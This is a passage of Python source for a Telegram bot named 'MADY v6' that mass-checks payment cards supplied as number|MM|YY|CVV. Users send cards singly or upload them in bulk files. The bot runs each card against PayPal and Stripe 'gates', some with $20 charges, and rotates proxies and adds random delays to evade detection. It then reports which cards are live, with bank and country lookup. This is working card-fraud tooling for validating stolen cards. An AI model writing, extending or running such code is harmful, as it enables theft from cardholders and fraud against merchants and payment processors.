        msg = """<b>❓ QUICK HELP</b>

<b>Single Card Format:</b>
<code>/command CARD|MM|YY|CVV</code>

<b>Examples:</b>
<code>/sa 4111111111111111|12|25|123</code>
<code>/c1 4222222222222222|06|26|456</code>

<b>Mass Check:</b>
1️⃣ Upload .txt file
2️⃣ Reply with command
3️⃣ View results

<b>Card Status:</b>
✅ APPROVED - Gate accepted
❌ DECLINED - Card rejected
🟢 Proxy ALIVE
🔴 Proxy DEAD"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "set_proxy":
        is_live = check_proxy()
        proxy_emoji = "🟢" if is_live else "🔴"
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_settings")],
        ]
        msg = f"""<b>📡 PROXY STATUS</b>

Status: {proxy_emoji} {'ALIVE' if is_live else 'DEAD'}

Checking... Please wait."""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "set_metrics":
        summary = get_summary()
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_settings")],
        ]
        msg = f"""<b>📊 GATEWAY METRICS</b>

<pre>{summary}</pre>"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "back_main":
        proxy_status_emoji = "🟢" if proxy_status["live"] else "🔴"
        msg = f"""<b>═══════════════════════════════════</b>
<b>          MADY v6 DASHBOARD</b>
<b>═══════════════════════════════════</b>

<b>📊 System Status</b>
└─ Proxy: {proxy_status_emoji} {'ALIVE' if proxy_status["live"] else 'DEAD'}

<b>Select a category below:</b>
"""
        keyboard = [
            [
                InlineKeyboardButton("💳 SINGLE", callback_data="cat_single"),
                InlineKeyboardButton("📦 BATCH", callback_data="cat_batch"),
            ],
            [
                InlineKeyboardButton("🔧 TOOLS", callback_data="cat_tools"),
                InlineKeyboardButton("🔗 PAIRED", callback_data="cat_paired"),
            ],
            [
                InlineKeyboardButton("🤖 AI", callback_data="cat_ai"),
                InlineKeyboardButton("⚙️ SETTINGS", callback_data="cat_settings"),
            ],
            [
                InlineKeyboardButton("❓ HELP", callback_data="cat_help"),
            ]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')

async def proxy_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /proxy command to check proxy status"""
    await update.message.reply_text("⏳ Checking proxy...")
    
    is_live = check_proxy()
    
    if is_live:
        try:
            response = requests.get('https://api.ipify.org?format=json', proxies=PROXY, timeout=10)
            ip = response.json().get('ip', 'Unknown')
            msg = f"🟢 <b>Proxy Status: LIVE</b>\n\n📍 IP: <code>{ip}</code>\n🌍 Location: US - Colorado - Denver"
        except (requests.RequestException, ValueError) as e:
            msg = "🟢 <b>Proxy Status: LIVE</b>"
    else:
        msg = "🔴 <b>Proxy Status: DEAD</b>\n\n⚠️ The proxy is not responding. Card checks may fail."
    
    # Show pool status
    pool_count = len(proxy_pool["proxies"])
    if pool_count > 0:
        msg += f"\n\n📦 <b>Proxy Pool:</b> {pool_count} proxies in rotation"
    
    await update.message.reply_text(msg, parse_mode='HTML')


async def setproxy_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Handle /setproxy command to add a proxy to the rotation pool.
    Usage: /setproxy http://user:pass@host:port
    """
    if not context.args:
        # Show current pool status
        pool_proxies = proxy_pool["proxies"]
        
        msg = "<b>🔧 Proxy Pool Manager</b>\n\n"
        
        if pool_proxies:
            msg += f"<b>Current Pool ({len(pool_proxies)} proxies):</b>\n"
            for i, proxy_url in enumerate(pool_proxies, 1):
                msg += f"  {i}. <code>{proxy_url}</code>\n"
        else:
            msg += "<i>No proxies in pool</i>\n"
        
        msg += "\n<b>Commands:</b>\n"
        msg += "• <code>/setproxy http://user:pass@host:port</code> - Add proxy\n"
        msg += "• <code>/setproxy clear</code> - Clear all custom proxies\n"
        msg += "• <code>/setproxy test</code> - Test all proxies in pool"
        
        await update.message.reply_text(msg, parse_mode='HTML')
        return
    
    arg = context.args[0].lower()
    
    # Clear command
    if arg == "clear":
        # Re-initialize with only hardcoded proxy
        init_proxy_pool()
        await update.message.reply_text(
            f"✅ <b>Proxy pool reset!</b>\n\n"
            f"Pool now contains {len(proxy_pool['proxies'])} proxy(s) from environment.",
            parse_mode='HTML'
        )
        return
    
    # Test command
    if arg == "test":
        if not proxy_pool["proxies"]:
            await update.message.reply_text("❌ No proxies in pool to test.", parse_mode='HTML')
            return
        
        status_msg = await update.message.reply_text("⏳ Testing proxies...", parse_mode='HTML')
        results = []
        
        for proxy_url in proxy_pool["proxies"]:
            try:
                proxy_dict = {'http': proxy_url, 'https': proxy_url}
                response = requests.get('https://api.ipify.org?format=json', proxies=proxy_dict, timeout=10)
                ip = response.json().get('ip', 'Unknown')
                results.append(f"🟢 {ip}")
            except:
                results.append(f"🔴 {proxy_url}")
        
        msg = "<b>🔍 Proxy Test Results</b>\n\n"
        for i, result in enumerate(results, 1):
            msg += f"{i}. {result}\n"
        
        await status_msg.edit_text(msg, parse_mode='HTML')
        return
    
    # Add new proxy
    new_proxy = context.args[0]
    
    # Basic validation
    if not (new_proxy.startswith('http://') or new_proxy.startswith('https://') or new_proxy.startswith('socks')):
        await update.message.reply_text(
            "❌ Invalid proxy format!\n\n"
            "<b>Supported formats:</b>\n"
            "• <code>http://host:port</code>\n"
            "• <code>http://user:pass@host:port</code>\n"
            "• <code>socks5://host:port</code>",
            parse_mode='HTML'
        )
        return
    
    # Check if already in pool
    if new_proxy in proxy_pool["proxies"]:
        await update.message.reply_text("⚠️ This proxy is already in the pool.", parse_mode='HTML')
        return
    
    # Add to pool
    proxy_pool["proxies"].append(new_proxy)
    
    # Test the new proxy
    status_msg = await update.message.reply_text("⏳ Testing new proxy...", parse_mode='HTML')
    
    try:
        proxy_dict = {'http': new_proxy, 'https': new_proxy}
        response = requests.get('https://api.ipify.org?format=json', proxies=proxy_dict, timeout=10)
        ip = response.json().get('ip', 'Unknown')
        
        await status_msg.edit_text(
            f"✅ <b>Proxy added to pool!</b>\n\n"
            f"📍 <b>IP:</b> <code>{ip}</code>\n"
            f"📦 <b>Pool size:</b> {len(proxy_pool['proxies'])} proxies\n\n"
            f"Proxies will rotate automatically during checks.",
            parse_mode='HTML'
        )
    except Exception as e:
        await status_msg.edit_text(
            f"⚠️ <b>Proxy added but test failed!</b>\n\n"
            f"<b>Error:</b> {str(e)[:50]}\n"
            f"📦 <b>Pool size:</b> {len(proxy_pool['proxies'])} proxies\n\n"
            f"The proxy may still work for some gateways.",
            parse_mode='HTML'
        )


async def metrics_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /metrics command to display gateway performance"""
    summary = get_summary()
    await update.message.reply_text(f"<pre>{summary}</pre>", parse_mode='HTML')


async def cache_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show cache statistics"""
    from gates.card_cache import get_cache_stats
    stats = get_cache_stats()
    msg = f"<b>Cache Statistics</b>\n\n"
    msg += f"Entries: {stats['size']}\n"
    msg += f"Hits: {stats['hits']}\n"
    msg += f"Misses: {stats['misses']}\n"
    msg += f"Hit Rate: {stats['hit_rate']:.1%}\n"
    await update.message.reply_text(msg, parse_mode='HTML')


async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /chk command"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card!\n\nFormat: <code>/chk XXXXXXXXXXXXXXXX|MM|YY|CVV</code>", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    
    # Parse card
    try:
        parts = card_input.split('|')
        if len(parts) != 4:
            await update.message.reply_text("❌ Invalid format!\n\nFormat: <code>XXXXXXXXXXXXXXXX|MM|YY|CVV</code>", parse_mode='HTML')
            return
        
        card_num = parts[0].strip()
        card_mon = parts[1].strip()
        # Convert to 4-digit year: pad with 20 if 2 or fewer digits, otherwise take last 4
        year_str = parts[2].strip()
        card_yer = f"20{year_str.zfill(2)}" if len(year_str) <= 2 else year_str[-4:]
        card_cvc = parts[3].strip()
        
        # Validate
        if not card_num.isdigit() or len(card_num) < 13:
            await update.message.reply_text("❌ Invalid card number!")
            return
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error parsing card: {str(e)}")
        return
    
    # /chk is for single card checking only
    if len(parts) > 4 or ',' in card_input:
        await update.message.reply_text(
            "⚠️ <b>Too many cards for /chk!</b>\n\n"
            "<code>/chk</code> is for single cards only.\n\n"
            "<b>For multiple cards:</b>\n"
            "1️⃣ Upload a text file\n"
            "2️⃣ Use <code>/mass</code> to check all cards",
            parse_mode='HTML'
        )
        return
    
    # Send processing message
    processing_msg = await update.message.reply_text(f"⏳ Checking card...\n{get_proxy_status_emoji()}")
    
    # Check the card with timing
    start_time = time.time()
    result, proxy_stat = check_card(card_num, card_mon, card_yer, card_cvc)
    elapsed_sec = round(time.time() - start_time, 2)
    
    # Determine status based on result
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Use centralized formatter with auto-caching
    formatted_response = await format_and_cache_response(
        gateway_name="PayPal",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_status["live"],
        bank_name=bank_name,
        country=country,
        amount_usd=get_gateway_amount('paypal')
    )
    
    await processing_msg.edit_text(formatted_response, parse_mode='HTML')

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle plain text messages (cards without command)"""
    text = update.message.text.strip()
    
    # Check if it looks like a card
    if '|' in text:
        parts = text.split('|')
        if len(parts) == 4 and parts[0].isdigit():
            # Treat as card
            context.args = [text]
            await check_command(update, context)
            return
    
    await update.message.reply_text("Send a card in format: <code>XXXXXXXXXXXXXXXX|MM|YY|CVV</code>\nOr use <code>/chk card</code>", parse_mode='HTML')

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle document uploads (txt files with card lists) - works in private and group chats"""
    print(f"\n[DEBUG-UPLOAD] ===== DOCUMENT RECEIVED =====")
    print(f"[DEBUG-UPLOAD] Update type: {type(update.message)}")
    print(f"[DEBUG-UPLOAD] Chat type: {update.message.chat.type}")
    print(f"[DEBUG-UPLOAD] Has document: {update.message.document is not None}")
    
    if update.message.document:
        try:
            file_obj = update.message.document
            file = await file_obj.get_file()
            user_id = update.message.from_user.id
            chat_id = update.message.chat_id
            message_id = update.message.message_id
            chat_type = update.message.chat.type  # 'private' or 'group' or 'supergroup'
            
            print(f"[DEBUG-UPLOAD] ✓ Document detected")
            print(f"[DEBUG-UPLOAD] User {user_id}, Chat {chat_id} ({chat_type}), Message {message_id}")
            print(f"[DEBUG-UPLOAD] Filename: {file_obj.file_name}")
            
            # Create directory for storing files
            os.makedirs("uploaded_files", exist_ok=True)
            
            # Use original filename if available, otherwise use file_id
            filename = file_obj.file_name or f"cards_{file.file_id}.txt"
            file_path = f"uploaded_files/user_{user_id}_{filename}"
            
            # Download file
            await file.download_to_drive(file_path)
            print(f"[DEBUG-UPLOAD] ✓ File downloaded to {file_path}")
            
            # Store file path for this user - CRITICAL: Use same structure for both chat types
            last_document[user_id] = {
                'path': file_path,
                'filename': filename,
                'file_obj': file_obj,
                'chat_id': chat_id,
                'message_id': message_id,
                'chat_type': chat_type
            }
            uploaded_files[user_id] = file_path
            
            print(f"[DEBUG-UPLOAD] ✓ Stored: last_document[{user_id}]")
            print(f"[DEBUG-UPLOAD] ✓ Stored: uploaded_files[{user_id}]")
            print(f"[DEBUG-UPLOAD] Keys in last_document: {list(last_document.keys())}")
            print(f"[DEBUG-UPLOAD] Keys in uploaded_files: {list(uploaded_files.keys())}")
            
            # Verify file content
            try:
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    lines = f.readlines()
                    card_count = sum(1 for line in lines if line.strip() and '|' in line)
                
                if card_count == 0:
                    await update.message.reply_text(
                        "⚠️ <b>No cards found in file!</b>\n\n"
                        "File format should be:\n"
                        "<code>CARD_NUMBER|MM|YY|CVV</code>\n"
                        "One card per line.",
                        parse_mode='HTML'
                    )
                else:
                    # File uploaded silently - no message needed
                    pass
            except Exception as e:
                await update.message.reply_text(f"❌ Error reading file: {str(e)}")
                # Clean up on error
                try:
                    os.remove(file_path)
                except OSError as e:
                    pass
        except Exception as e:
            await update.message.reply_text(f"❌ Error uploading file: {str(e)}")

async def mass_check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Check all cards from replied-to document or last uploaded file - works in private and group chats"""
    
    user_id = update.message.from_user.id
    chat_id = update.message.chat_id
    chat_type = update.message.chat.type
    file_obj = None
    filename = None
    file_path = None
    
    print(f"\n[DEBUG-MASS] ===== /mass COMMAND START =====")
    print(f"[DEBUG-MASS] User {user_id}, Chat {chat_id} ({chat_type})")
    print(f"[DEBUG-MASS] Has reply_to_message: {update.message.reply_to_message is not None}")
    
    # Method 1: Check if this is a reply to a document (works in both private and group)
    if update.message.reply_to_message:
        replied_msg = update.message.reply_to_message
        print(f"[DEBUG-MASS] ✓ Found reply_to_message")
        print(f"[DEBUG-MASS]   - Has document: {replied_msg.document is not None}")
        
        if replied_msg.document:
            print(f"[DEBUG-MASS] ✓✓ DETECTED REPLY TO DOCUMENT - downloading...")
            file_obj = replied_msg.document
            filename = file_obj.file_name or f"cards_{file_obj.file_id}.txt"
            file = await file_obj.get_file()
            
            os.makedirs("uploaded_files", exist_ok=True)
            file_path = f"uploaded_files/user_{user_id}_{filename}"
            await file.download_to_drive(file_path)
            print(f"[DEBUG-MASS] ✓✓ Downloaded to: {file_path}")
            
            # Store for future use
            last_document[user_id] = {
                'path': file_path,
                'filename': filename,
                'file_obj': file_obj,
                'chat_id': chat_id,
                'message_id': replied_msg.message_id,
                'chat_type': chat_type
            }
            uploaded_files[user_id] = file_path
    
    # Method 2: Fallback to last uploaded document (works in both private and group)
    if not file_path and user_id in last_document:
        print(f"[DEBUG-MASS] ✓ Fallback to last_document[{user_id}]")
        file_path = last_document[user_id]['path']
        filename = last_document[user_id]['filename']
        print(f"[DEBUG-MASS]   File: {filename}")
    
    # Method 3: Fallback to uploaded_files (works in both private and group)
    if not file_path and user_id in uploaded_files:
        print(f"[DEBUG-MASS] ✓ Fallback to uploaded_files[{user_id}]")
        file_path = uploaded_files[user_id]
        filename = file_path.split('/')[-1]
    
    if not file_path:
        print(f"[DEBUG-MASS] ✗✗ NO FILE FOUND")
        print(f"[DEBUG-MASS] last_document.keys(): {list(last_document.keys())}")
        print(f"[DEBUG-MASS] uploaded_files.keys(): {list(uploaded_files.keys())}")
        await update.message.reply_text(
            "❌ <b>No document to check!</b>\n\n"
            "<b>Steps:</b>\n"
            "1️⃣ Upload a text file with cards\n"
            "2️⃣ Reply to the file with <code>/mass</code>\n\n"
            "<b>Card format:</b>\n"
            "<code>CARD_NUMBER|MM|YY|CVV</code>",
            parse_mode='HTML'
        )
        return
    
    # Verify file exists
    if not file_path or not os.path.exists(file_path):
        await update.message.reply_text("❌ File not found! Please upload a new file.")
        if user_id in last_document:
            del last_document[user_id]
        if user_id in uploaded_files:
            del uploaded_files[user_id]
        return
    
    print(f"[DEBUG] Processing file: {file_path}")
    
    # Read and parse cards
    cards = []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if not line or '|' not in line:
                    continue
                
                parts = line.split('|')
                if len(parts) == 4:
                    # Validate card format
                    card_num = parts[0].strip()
                    if card_num.isdigit() and len(card_num) >= 13:
                        year_val = parts[2].strip()
                        card_yer_val = f"20{year_val.zfill(2)}" if len(year_val) <= 2 else year_val[-4:]
                        cards.append({
                            'num': card_num,
                            'mon': parts[1].strip(),
                            'yer': card_yer_val,
                            'cvc': parts[3].strip()
                        })
    except Exception as e:
        print(f"[DEBUG] Error reading file: {e}")
        await update.message.reply_text(f"❌ Error reading file: {str(e)}")
        return
    
    print(f"[DEBUG] Found {len(cards)} valid cards")
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found in file!\n\nFormat: CARD|MM|YY|CVV (one per line)")
        return
    
    # Send mass check start message with new formatter
    start_msg = format_mass_check_start(
        gateway_name="PayPal Multi-Check",
        filename=filename,
        total_cards=len(cards),
        proxy_status=proxy_status["live"]
    )
    status_msg = await update.message.reply_text(start_msg, parse_mode='HTML')
    
    # Store this check as ongoing (use check number system)
    check_num = get_next_check_number(user_id)
    register_check(user_id, check_num)
    
    approved_cards = []
    cvv_mismatch_cards = []
    insufficient_cards = []
    failed_cards = []
    check_start_time = time.time()
    
    # Check each card
    for idx, card in enumerate(cards, 1):
        # Check if stop was requested
        if should_stop(user_id, check_num):
            print(f"[DEBUG] Stop requested by user {user_id} for check #{check_num}")
            await status_msg.reply_text(
                f"⏹️ <b>Mass check #{check_num} stopped!</b>\n\n"
                f"Progress: {idx-1}/{len(cards)} cards checked",
                parse_mode='HTML'
            )
            break
        
        try:
            # Update progress every 10 cards with new formatter
            if idx % 10 == 0:
                progress_msg = format_mass_check_progress(idx, len(cards))
                try:
                    await status_msg.reply_text(progress_msg, parse_mode='HTML')
                except (Exception,) as e:
                    pass
            
            # Check the card with timing
            card_start = time.time()
            result, _ = check_card(card['num'], card['mon'], card['yer'], card['cvc'])
            card_elapsed = round(time.time() - card_start, 2)
            
            print(f"[DEBUG] Card {idx}: {card['num'][:6]}... - Result: {result}")
            
            # Determine card status
            card_status = ApprovalStatus.DECLINED
            if result and "Error" not in result:
                if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
                    card_status = ApprovalStatus.APPROVED
                elif "cvv" in result.lower():
                    card_status = ApprovalStatus.CVV_ISSUE
                elif "insufficient" in result.lower():
                    card_status = ApprovalStatus.INSUFFICIENT_FUNDS
            
            card_full = f"{card['num']}|{card['mon']}|{card['yer']}|{card['cvc']}"
            
            # Show approved/CVV/insufficient cards, suppress declined
            if card_status == ApprovalStatus.APPROVED:
                approved_cards.append(card_full)
                card_type = info_cards(card['num'])
                
                # Use new formatter for approved card
                approved_msg = format_approved_response_v2(
                    gateway_name="PayPal",
                    card_input=card_full,
                    elapsed_sec=card_elapsed,
                    amount_charged="$20.00",
                    security_type=detect_security_type(result),
                    vbv_status="Successful",
                    proxy_alive=proxy_status["live"],
                    progress=f"{len(approved_cards)}/{len(cards)}"
                )
                try:
                    await update.message.reply_text(approved_msg, parse_mode='HTML')
                except Exception as e:
                    print(f"[DEBUG] Error posting approved card: {e}")
            
            elif card_status == ApprovalStatus.CVV_ISSUE:
                cvv_mismatch_cards.append(card_full)
                card_type = info_cards(card['num'])
                
                approved_msg = format_approved_response_v2(
                    gateway_name="PayPal",
                    card_input=card_full,
                    elapsed_sec=card_elapsed,
                    amount_charged="CVV Mismatch",
                    security_type=detect_security_type(result),
                    vbv_status="Failed",
                    proxy_alive=proxy_status["live"],
                    progress=f"{len(cvv_mismatch_cards)}/{len(cards)}"
                )
                try:
                    await update.message.reply_text(approved_msg, parse_mode='HTML')
                except Exception as e:
                    print(f"[DEBUG] Error posting CVV card: {e}")
            
            elif card_status == ApprovalStatus.INSUFFICIENT_FUNDS:
                insufficient_cards.append(card_full)
                card_type = info_cards(card['num'])
                
                approved_msg = format_approved_response_v2(
                    gateway_name="PayPal",
                    card_input=card_full,
                    elapsed_sec=card_elapsed,
                    amount_charged="Insufficient Funds",
                    security_type=detect_security_type(result),
                    vbv_status="N/A",
                    proxy_alive=proxy_status["live"],
                    progress=f"{len(insufficient_cards)}/{len(cards)}"
                )
                try:
                    await update.message.reply_text(approved_msg, parse_mode='HTML')
                except Exception as e:
                    print(f"[DEBUG] Error posting insufficient funds card: {e}")
            else:
                # Suppress declined cards
                failed_cards.append(card_full)
            
            # Add delay between requests (non-blocking)
            await asyncio.sleep(random.randint(5, 10))
            
        except Exception as e:
            card_full = f"{card['num']}|{card['mon']}|{card['yer']}|{card['cvc']}"
            failed_cards.append(card_full)
            await asyncio.sleep(random.randint(2, 5))
    
    # Send final summary with new formatter
    total_check_time = round(time.time() - check_start_time, 2)
    summary_msg = format_mass_summary_v2(
        gateway_name="PayPal",
        total=len(cards),
        approved=len(approved_cards),
        cvv_mismatch=len(cvv_mismatch_cards),
        insufficient_funds=len(insufficient_cards),
        failed=len(failed_cards),
        elapsed_sec=total_check_time,
        proxy_alive=proxy_status["live"]
    )
    
    try:
        await status_msg.reply_text(summary_msg, parse_mode='HTML')
    except Exception as e:
        print(f"[DEBUG] Error sending summary: {e}")
    
    # Clean up
    try:
        os.remove(file_path)
    except OSError as e:
        pass
    
    # Clear stored document
    if user_id in last_document:
        del last_document[user_id]
    if user_id in uploaded_files:
        del uploaded_files[user_id]
    
    # Clear ongoing check (use check number system)
    unregister_check(user_id, check_num)

async def stop_check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop a specific mass check by number (e.g., /stop1, /stop2)"""
    user_id = update.message.from_user.id
    text = update.message.text.strip()
    
    # Parse check number from command
    # /stop (bare) = show active checks
    # /stopN = stop check number N
    if text == "/stop":
        # Show all active checks
        if user_id not in ongoing_checks or not ongoing_checks[user_id]:
            await update.message.reply_text(
                "❌ <b>No active checks!</b>\n\n"
                "Use <code>/mass</code> or a gateway command to start a mass check.",
                parse_mode='HTML'
            )
            return
        
        active_checks = list(ongoing_checks[user_id].keys())
        msg = f"<b>🔢 Active Mass Checks:</b>\n\n"
        for num in sorted(active_checks):
            msg += f"• <code>/stop{num}</code> - Mass Check #{num}\n"
        msg += f"\n<b>Total:</b> {len(active_checks)} active"
        await update.message.reply_text(msg, parse_mode='HTML')
        return
    
    # Extract number from /stopN
    num_part = text[5:]  # Everything after "/stop"
    if not num_part.isdigit():
        await update.message.reply_text(
            "❌ <b>Invalid command!</b>\n\n"
            "Use <code>/stop</code> to see active checks\n"
            "Or <code>/stop1</code>, <code>/stop2</code>, etc. to stop a specific check.",
            parse_mode='HTML'
        )
        return
    
    check_num = int(num_part)
    
    # Check if this check exists
    if not is_check_active(user_id, check_num):
        await update.message.reply_text(
            f"❌ <b>No active check #{check_num}!</b>\n\n"
            "Use <code>/stop</code> to see all active checks.",
            parse_mode='HTML'
        )
        return
    
    # Request stop for this specific check
    request_stop(user_id, check_num)
    await update.message.reply_text(
        f"⏹️ <b>Stopping Mass Check #{check_num}...</b>\n\n"
        "The check will be cancelled after the current card is processed.",
        parse_mode='HTML'
    )


async def stripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stripe - supports single card or batch of up to 25 cards"""
    raw_text = update.message.text
    for prefix in ['/s ', '/stripe ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, stripe_check, "Stripe", "stripe")


async def mass_with_gateway(update: Update, context: ContextTypes.DEFAULT_TYPE, gateway_fn, gateway_name: str):
    """Generic runner to process a mass file using a provided gateway function.
    
    IMPORTANT: This spawns a background task so the bot remains responsive during batch operations.
    The handler returns immediately after starting the batch, allowing other commands to be processed.
    """
    user_id = update.message.from_user.id
    chat_id = update.message.chat_id
    
    async def run_mass_check_background():
        """Background task wrapper for mass check"""
        async with file_check_semaphore:
            try:
                await _mass_with_gateway_impl(update, context, gateway_fn, gateway_name, user_id, chat_id)
            except Exception as e:
                print(f"[ERROR] Mass check background task failed: {e}")
                try:
                    await update.message.reply_text(f"❌ Mass check failed: {str(e)[:100]}")
                except:
                    pass
    
    context.application.create_task(run_mass_check_background())

async def _mass_with_gateway_impl(update: Update, context: ContextTypes.DEFAULT_TYPE, gateway_fn, gateway_name: str, user_id: int, chat_id: int):
    """Implementation of mass gateway check (runs inside file_check_semaphore)."""
    
    # Get unique check number for this mass check
    check_num = get_next_check_number(user_id)
    register_check(user_id, check_num)

    # Determine file path
    file_path = None
    filename = None
    if update.message.reply_to_message and update.message.reply_to_message.document:
        replied_msg = update.message.reply_to_message
        file_obj = replied_msg.document
        filename = file_obj.file_name or f"cards_{file_obj.file_id}.txt"
        file = await file_obj.get_file()
        os.makedirs("uploaded_files", exist_ok=True)
        file_path = f"uploaded_files/user_{user_id}_{filename}"
        await file.download_to_drive(file_path)
        last_document[user_id] = {'path': file_path, 'filename': filename, 'file_obj': file_obj, 'chat_id': chat_id, 'message_id': replied_msg.message_id, 'chat_type': update.message.chat.type}
        uploaded_files[user_id] = file_path

    if not file_path and user_id in last_document:
        file_path = last_document[user_id]['path']
        filename = last_document[user_id]['filename']
    if not file_path and user_id in uploaded_files:
        file_path = uploaded_files[user_id]
        filename = file_path.split('/')[-1]

    if not file_path or not os.path.exists(file_path):
        unregister_check(user_id, check_num)
        await update.message.reply_text("❌ No document to check or file missing. Upload a file and reply with this command.")
        return

    # Read cards
    cards = []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if not line or '|' not in line:
                    continue
                parts = line.split('|')
                if len(parts) == 4:
                    card_num = parts[0].strip()
                    if card_num.isdigit() and len(card_num) >= 13:
                        year_val = parts[2].strip()
                        card_yer_val = f"20{year_val.zfill(2)}" if len(year_val) <= 2 else year_val[-4:]
                        cards.append({'num': card_num, 'mon': parts[1].strip(), 'yer': card_yer_val, 'cvc': parts[3].strip()})
    except Exception as e:
        unregister_check(user_id, check_num)
        await update.message.reply_text(f"❌ Error reading file: {e}")
        return

    if not cards:
        unregister_check(user_id, check_num)
        await update.message.reply_text("❌ No valid cards found in file!")
        return

    status_msg = await update.message.reply_text(
        f"<b>🚀 Mass Check #{check_num} Started</b>\n\n"
        f"<b>Gateway:</b> {gateway_name}\n"
        f"<b>File:</b> {filename}\n"
        f"<b>Total Cards:</b> {len(cards)}\n"
        f"<b>Stop Command:</b> <code>/stop{check_num}</code>",
        parse_mode='HTML'
    )

    # Check proxy health before starting mass checks
    proxy_healthy = await asyncio.to_thread(validate_proxy_before_request)
    if not proxy_healthy:
        await status_msg.reply_text("⚠️ Warning: Proxy is not responding. Continuing anyway...", parse_mode='HTML')

    # Store status message for this specific check (enables concurrent mass checks)
    check_status[f"{user_id}_{check_num}"] = status_msg
    
    # NEW: Track stats for this specific file check
    check_key = f"{user_id}_{check_num}"
    concurrent_file_stats[check_key] = {
        "approved": 0,
        "failed": 0,
        "status_msg": status_msg,
        "cards_processed": 0,
        "gateway": gateway_name
    }

    approved = []
    failed = []
    approved_count_for_progress = 0
    
    async def check_card_with_limit(idx, card):
        """Process a single card with semaphore concurrency limit (Issue 2)"""
        nonlocal approved_count_for_progress
        async with mass_check_semaphore:
            # Check if stop was requested for this specific check
            if should_stop(user_id, check_num):
                return None  # Signal to stop
            
            # Time the gateway call
            start_time = time.time()
            res, proxy_ok = await call_gateway_with_timeout(gateway_fn, card['num'], card['mon'], card['yer'], card['cvc'], timeout=22, proxy=PROXY, gateway_name=gateway_name)
            elapsed_ms = int((time.time() - start_time) * 1000)
            
            # Use response formatter to determine approval status
            status = ApprovalStatus.DECLINED
            if res and "Error" not in res:
                if any(keyword in res.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
                    status = ApprovalStatus.APPROVED
                elif "cvv" in res.lower():
                    status = ApprovalStatus.CVV_ISSUE
                elif "insufficient" in res.lower():
                    status = ApprovalStatus.INSUFFICIENT_FUNDS
            
            is_approved = status == ApprovalStatus.APPROVED
            
            # Record metrics
            record_metric(gateway_name, card['num'][:6], status.value, elapsed_ms, user_id=user_id)
            
            card_full = f"{card['num']}|{card['mon']}|{card['yer']}|{card['cvc']}"
            if is_approved or status in [ApprovalStatus.CVV_ISSUE, ApprovalStatus.INSUFFICIENT_FUNDS]:
                approved.append(card_full)
                approved_count_for_progress += 1
                
                # Post individual approved card with full details (auto-caching handled by formatter)
                bank_name, country = lookup_bin_info(card['num'])
                elapsed_sec = elapsed_ms / 1000
                
                formatted_response = await format_and_cache_response(
                    gateway_name=gateway_name,
                    card_input=card_full,
                    status=status,
                    message=res,
                    elapsed_sec=elapsed_sec,
                    security_type=detect_security_type(res),
                    vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
                    proxy_alive=proxy_ok,
                    bank_name=bank_name,
                    country=country,
                    amount_usd=get_gateway_amount(gateway_name.lower().replace(' ', '_'))
                )
                try:
                    await status_msg.reply_text(formatted_response, parse_mode='HTML')
                    print(f"[DEBUG] Posted approved card: {card['num'][:6]}***")
                except Exception as e:
                    print(f"[ERROR] Failed to post approved card: {e}")
            else:
                failed.append(card_full)
            
            # STATIC MESSAGE: Edit the same status_msg every 10 cards instead of replying
            if idx % 10 == 0:
                progress_text = f"""<b>📊 Progress - Check #{check_num}</b>

<b>Gateway:</b> {gateway_name}
<b>File:</b> {filename}

<b>Cards Processed:</b> {idx}/{len(cards)}
<b>✅ Approved:</b> {approved_count_for_progress}
<b>❌ Declined:</b> {len(failed)}
<b>Approval Rate:</b> {round(approved_count_for_progress/idx*100, 1) if idx > 0 else 0}%"""
                try:
                    await status_msg.edit_text(progress_text, parse_mode='HTML')
                except (Exception,) as e:
                    pass
            
            await asyncio.sleep(random.randint(5, 10))
            return idx
    
